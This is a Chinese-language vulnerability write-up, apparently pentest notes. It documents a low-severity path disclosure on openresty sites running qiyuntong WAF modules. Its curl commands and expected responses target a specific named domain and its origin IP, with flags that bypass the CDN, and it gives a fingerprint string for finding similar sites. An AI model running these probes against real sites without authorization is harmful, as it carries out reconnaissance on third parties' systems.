# openresty + 奇云通(qiyuntong) WAF error_page 缺失模板 → PATH_INFO 触发内部绝对路径回显

## 一句话
在引入了 `include/common/sd_modules/` WAF 模块的 location 上，给**真实存在的 .php** 追加 PATH_INFO，
nginx 会走 error_page 去渲染一个根本没部署的 WAF 404 模板，把内部部署绝对路径原样回给匿名用户。

## 前置条件
1. 目标由 **openresty** 承载（`Server: openresty`），部署目录形如 `/data/nginx/<产品名>/`。
2. 该 vhost 的配置里 include 了类似 `qiyuntong/include/common/sd_modules/*.conf` 的 WAF 模块。
3. 站点存在**真实可用**的 PHP 脚本（如 `/admin/index.php`、`/admin/login.php`），后端 PHP-FPM。
4. 能直连源站。本机有 HTTP 代理 / fake-ip 时必须 `--noproxy '*'`；有 CDN 时用
   `--resolve <域名>:443:<源站IP>` 保持 SNI 与 Host 都是真实域名。
5. **无需任何认证 / Cookie / Token。**

## 复现步骤（三组对照，缺一条会误判）

### a) 先取 PHP-FPM 原生 404 基线
```bash
curl -sk --noproxy '*' --path-as-is \
  --resolve qiankunimage.com:443:120.79.217.133 \
  "https://qiankunimage.com/zzz-notexist.php" -D -
```
期望：
```
HTTP/1.1 404 Not Found
（body 25 字节）No input file specified.
```
作用：证明「不存在的 .php」是 PHP-FPM 原生 25B，不是后面那段 84B。

### b) 确认脚本真实存在
```bash
curl -sk --noproxy '*' -o /dev/null \
  --resolve qiankunimage.com:443:120.79.217.133 -w '%{http_code} %{size_download}\n' \
  "https://qiankunimage.com/admin/login.php"
```
期望：`200 13253`（200 + 一个正常登录页体量）。

### c) 核心一发：真实 .php + PATH_INFO
```bash
curl -sk --noproxy '*' --path-as-is \
  --resolve qiankunimage.com:443:120.79.217.133 \
  "https://qiankunimage.com/admin/index.php/x" -D -
```
命中回显：
```
HTTP/1.1 404 Not Found
Server: openresty
...
（body 84 字节）
Templace File [/data/nginx/qiyuntong/include/common/sd_modules//404.html] Not Found!
```
> `Templace` 是产品自带的拼写错误，可直接作为指纹字符串 grep。

### d) 归因对照（证明依赖 WAF include，而非全站兜底）
```bash
curl -sk --noproxy '*' --path-as-is \
  --resolve qiankunimage.com:443:120.79.217.133 \
  "https://qiankunimage.com/index.php/x" -o /dev/null -w '%{http_code} %{size_download}\n'
```
本例根目录脚本返回应用自定义 404（2145B），与 `/admin/` 下的 84B 完全不同
⇒ 泄露点挂在「该 location 是否 include 了 sd_modules」上。

## 判据
- 正文同时包含 `Templace File [`、`Not Found!` 与一条 `/…/include/…/404.html` 绝对路径 ⇒ 命中。
- 命中即拿到：部署基目录（`/data/nginx/qiyuntong/`）+ WAF 产品（qiyuntong）+ 模块目录结构
  （`include/common/sd_modules/`）。可据此判断 WAF 型号、推断同类站点的目录布局。

## 已证否（不要重复投入）
| 尝试 | 结果 |
|---|---|
| `GET /admin/login.php/x?mod=TEST` | 正文仍为固定 `sd_modules//404.html`，路径不变 |
| 加 `X-Module: TEST` 请求头 | 不变 |
| 改 Cookie | 不变 |

⇒ 模板路径**写死在 nginx 配置**，用户输入无法影响，**不可升级为 LFI / 任意文件读取**。
本条止步于信息泄露，严重度 low。

## 常见失败原因
1. 走了本地代理 / CDN：拿到代理页或边缘 404 → 加 `--noproxy '*'`、`--resolve` 钉源站。
2. 请求的 `.php` 本身不存在：退化为 25B `No input file specified.`，此时**不能判"无漏洞"**，
   换一个已确认存在的脚本再试（先跑 b 步）。
3. 未加 `--path-as-is`：curl 把 `/x` 归一化掉，退化为普通 404。
4. 该站点没用 qiyuntong/sd_modules 这类模块（例如自研 WAF），回显格式不同，需按实际正文重新定指纹。